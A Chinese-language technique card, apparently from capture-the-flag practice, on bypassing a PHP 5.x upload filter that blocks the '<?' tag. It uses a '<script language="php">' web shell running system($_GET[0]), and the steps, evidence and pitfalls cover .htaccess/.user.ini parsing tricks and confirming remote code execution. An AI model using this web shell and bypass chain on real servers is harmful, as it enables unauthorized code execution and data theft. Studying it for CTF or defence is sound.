---
id: php-script-language-tag-bypass-open-tag-filter
name: 上传内容过滤只 ban `<?` 时：用 `<script language="php">` 标签绕过（PHP 5.x）
description: 上传点内容过滤拦的是 PHP 开标签 `<?`（`<?php`/`<?=` 全挂）时，PHP 5.x 仍支持的 `<script language="php">…</script>` 不含 `<?`，可原样通过并被执行。
tags: [web, harvested]
stage: search
domain: [web]
phase: expert
source: harvested
imported_at: 2026-12-02
---

# 上传内容过滤只 ban `<?` 时：用 `<script language="php">` 标签绕过（PHP 5.x）

## 触发信号
- 上传点对文件**内容**做黑名单，命中时回显固定文案（如「这不还是php?」），扩展名黑名单是另一条独立文案（如「你打不开的，别试了」）——两条文案分开，说明是两道独立检查。
- 响应头 `x-powered-by: PHP/5.x`（关键：PHP 7 已移除 `<script language="php">`，PHP 5 才有）。
- 侦察阶段常误判成「只 ban `<?php`，`<?=` 放行」。**必须自己复测**：单独上传内容为 `<?`、`<?=`、`<?php`、`<? echo 1;?>` 的四个文件，若全部被拦，说明 ban 的是 `<?` 这个前缀本身，短标签路线彻底死掉。

## 步骤
1. **先分离两道检查**：用「合法扩展名 + 恶意内容」和「恶意扩展名 + 合法内容」各发一次，确认扩展名检查与内容检查是独立的两个 oracle，各自有独立文案。
2. **摸清内容黑名单的最小命中子串**（二分，别猜）：`<?` / `<?=` / `<?php` / `php` / `system` / `$_GET` 逐个单独上传。常见结论是只 ban `<?`（`php`、`system`、`$_GET` 都放行）。
3. **用 PHP 5 的 script 标签替代开标签**：
   ```
   <script language="php">system($_GET[0]);</script>
   ```
   整串不含 `<?`，通过内容检查；PHP 5.x 的 lexer 仍把它当 `<?php ... ?>` 处理，执行结果一致。
4. **落地执行**：该文件本身需要被 PHP handler 处理。两条路：
   - 若上传目录里已有可执行后缀（`.php`）或能通过 `.user.ini` / `.htaccess` 让 `.jpg` 被解析，直接访问即可；
   - 命令用 `$_GET[0]` 这类短参数名，避免引号在 URL 里被折腾；读文件时若 `cat` 被 WAF 拦，用 `base64` 包一层。
5. **验证 RCE**：`GET /upload/x.jpg?0=id` → 回显 `uid=33(www-data)` 即成功；再 `ls -la /` 定位 flag 文件（常见在根目录，文件名不含 `flag` 字样，如 `/this_is_flag`），最后 `cat` 读出。

## 证据
- 内容 `<?php phpinfo();?>` / `<?PHP echo 1;?>` / `<?= system('ls');?>` / 单独 `<?` → 全部回显「这不还是php?」。
- 内容 `<script language="php">system('ls');</script>` → `upload successful: /upload/s1.jpg`，且 `GET /upload/s1.jpg` 返回目录列表 → 代码被执行。
- 反证：裸字符串 `php`、`system`、`$_GET` 单独上传均成功 → 黑名单只针对 `<?` 前缀，不是关键字。

## 坑
- **别信「`<?=` 短标签放行」的二手结论**：`<?=` 同样以 `<?` 开头，只要过滤是 `strpos($content,'<?')` 或 `preg_match('/<\?/')`，短标签一样死。必须自己发一次 `<?=` 验证。
- **`<script language="php">` 只在 PHP 5.x 有效**：PHP 7.0 起该标签被移除，会原样输出成 HTML 文本（看起来「上传成功但没执行」）。先看 `x-powered-by` 再决定用不用这招。
- **别把「上传成功」当「能执行」**：`.jpg` 默认不被 PHP handler 处理，回读得到的是源码原文。必须再配一条解析链（`.htaccess` 的 `AddType`、`.user.ini` 的 `auto_prepend_file`，或直接落到 `.php` 后缀）。
- **同一应用可能有多个入口**（反代 + 后端直连），过滤逻辑相同但解析配置可能不同；两个入口都要试，别只在一个入口上判死。
- 命令里带引号/空格时优先用 `$_GET[0]` 传参，而不是把命令硬编码进文件，省去反复重传。
